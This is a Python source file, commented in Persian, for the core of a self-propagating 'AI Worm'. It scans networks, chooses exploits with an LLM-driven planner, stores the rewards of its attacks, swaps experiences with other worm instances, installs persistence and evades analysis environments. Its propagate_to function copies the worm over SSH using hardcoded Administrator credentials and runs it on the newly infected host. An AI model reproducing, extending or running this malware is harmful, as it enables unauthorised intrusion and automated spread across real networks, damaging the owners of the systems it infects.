import sqlite3
import json
import time
import random
import threading
from dataclasses import dataclass, asdict
from typing import List, Dict, Any, Optional
import logging

logging.basicConfig(level=logging.INFO, format='[%(asctime)s] %(message)s')
logger = logging.getLogger("WormCore")

# ---------- دیتابیس تجربیات ----------
class ExperienceDB:
    def __init__(self, db_path="memory/worm_memory.db"):
        self.conn = sqlite3.connect(db_path, check_same_thread=False)
        self.cursor = self.conn.cursor()
        self._init_tables()
    
    def _init_tables(self):
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS experiences (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                target_signature TEXT,
                action_name TEXT,
                reward INTEGER,
                timestamp REAL,
                details TEXT
            )
        ''')
        self.cursor.execute('''
            CREATE TABLE IF NOT EXISTS cve_knowledge (
                cve_id TEXT PRIMARY KEY,
                service_pattern TEXT,
                exploit_code TEXT,
                success_rate REAL
            )
        ''')
        self.conn.commit()
    
    def store_experience(self, target_sig: str, action: str, reward: int, details=""):
        self.cursor.execute(
            "INSERT INTO experiences (target_signature, action_name, reward, timestamp, details) VALUES (?,?,?,?,?)",
            (target_sig, action, reward, time.time(), details)
        )
        self.conn.commit()
    
    def get_best_action(self, target_sig: str) -> Optional[tuple]:
        self.cursor.execute('''
            SELECT action_name, AVG(reward) as avg_reward
            FROM experiences
            WHERE target_signature=?
            GROUP BY action_name
            ORDER BY avg_reward DESC
            LIMIT 1
        ''', (target_sig,))
        return self.cursor.fetchone()
    
    def get_all_experiences(self, limit=1000):
        self.cursor.execute("SELECT target_signature, action_name, reward FROM experiences ORDER BY timestamp DESC LIMIT ?", (limit,))
        return self.cursor.fetchall()
    
    def close(self):
        self.conn.close()

# ---------- مدل داده وضعیت ----------
@dataclass
class EnvironmentState:
    target_ip: str
    open_ports: List[int]
    service_banners: Dict[int, str]
    os_guess: str = "unknown"
    firewall_detected: bool = False
    extra: Dict = None
    
@dataclass
class Action:
    name: str
    parameters: Dict[str, Any]
    
# ---------- کلاس اصلی کرم ----------
class AIWorm:
    def __init__(self, config):
        self.config = config
        self.memory = ExperienceDB(config.DB_PATH)
        self.planner = None   # از ماژول planner بارگذاری می‌شود
        self.executor = None
        self.recon = None
        self.learning = None
        self.swarm = None
        self.stealth = None
        self.infected_hosts = set()
        self.running = True
    
    def init_modules(self):
        # بارگذاری پویا ماژول‌ها (برای جلوگیری از Import دایره‌ای)
        from modules.recon import ReconModule
        from modules.planner import PlannerModule
        from modules.executor import ExecutorModule
        from modules.learning import LearningModule
        from modules.swarm import SwarmModule
        from modules.stealth import StealthModule
        from modules.persistence import PersistenceModule
        
        self.recon = ReconModule(self.config)
        self.planner = PlannerModule(self.config, self.memory)
        self.executor = ExecutorModule(self.config)
        self.learning = LearningModule(self.config, self.memory, self.planner.llm_model)
        self.swarm = SwarmModule(self.config, self.memory)
        self.stealth = StealthModule(self.config)
        self.persistence = PersistenceModule(self.config)
    
    def run(self):
        logger.info("[+] AI Worm Core started. Entering main loop.")
        self.init_modules()
        
        # نصب persistence در صورت عدم وجود (اولین اجرا)
        self.persistence.install()
        
        while self.running:
            try:
                # مخفی‌سازی: چک کردن محیط تحلیل
                if self.stealth.is_analysis_env():
                    logger.warning("[!] Analysis environment detected. Sleeping...")
                    time.sleep(600)
                    continue
                
                # 1. اسکن شبکه
                targets = self.recon.scan_network()
                logger.info(f"[*] Found {len(targets)} potential targets")
                
                # 2. برای هر هدف، تصمیم بگیر و حمله کن
                for target in targets:
                    if target.target_ip in self.infected_hosts:
                        continue
                    
                    # استفاده از ماژول برنامه‌ریز برای انتخاب اقدام
                    action = self.planner.decide_action(target)
                    logger.info(f"[!] Decision: {action.name} on {target.target_ip}")
                    
                    # 3. اجرای اکسپلویت
                    result = self.executor.execute(action)
                    
                    # 4. یادگیری از نتیجه
                    reward = self.learning.calculate_reward(result)
                    self.memory.store_experience(
                        target_sig=self.planner._create_signature(target),
                        action_name=action.name,
                        reward=reward,
                        details=result.output
                    )
                    
                    # 5. به‌روزرسانی آنلاین مدل (در صورت موفقیت تکراری)
                    if reward > 50:
                        self.learning.update_model_from_experience()
                    
                    # 6. در صورت موفقیت، اضافه به لیست آلوده‌ها و انتشار
                    if result.success:
                        self.infected_hosts.add(target.target_ip)
                        self.propagate_to(target.target_ip)
                
                # 7. هماهنگی با سایر کرم‌ها (Swarm)
                self.swarm.exchange_experiences()
                
                # 8. خواب با جیتر
                sleep_time = random.uniform(*self.config.SLEEP_JITTER)
                logger.info(f"[*] Sleeping for {sleep_time:.1f} seconds")
                time.sleep(sleep_time)
                
            except Exception as e:
                logger.error(f"[ERROR] Main loop: {e}", exc_info=True)
                time.sleep(60)
    
    def propagate_to(self, new_host: str):
        """کپی کردن خود بر روی میزبان جدید (مثلاً از طریق SCP یا PsExec)"""
        logger.info(f"[+] Propagating to {new_host}")
        # پیاده‌سازی بستگی به محیط هدف دارد: SSH با کلید، SMB، و ... 
        # اینجا یک نمونه ساده برای SSH فرضی
        try:
            import paramiko
            ssh = paramiko.SSHClient()
            ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
            ssh.connect(new_host, username="Administrator", password="P@ssw0rd")
            # کپی کردن فایل کرم
            sftp = ssh.open_sftp()
            sftp.put(__file__, "/tmp/worm.py")
            sftp.close()
            # اجرا
            ssh.exec_command("python3 /tmp/worm.py &")
            ssh.close()
            logger.info(f"[+] Successfully propagated to {new_host}")
        except Exception as e:
            logger.error(f"Propagation failed: {e}")
    
    def stop(self):
        self.running = False
        self.memory.close()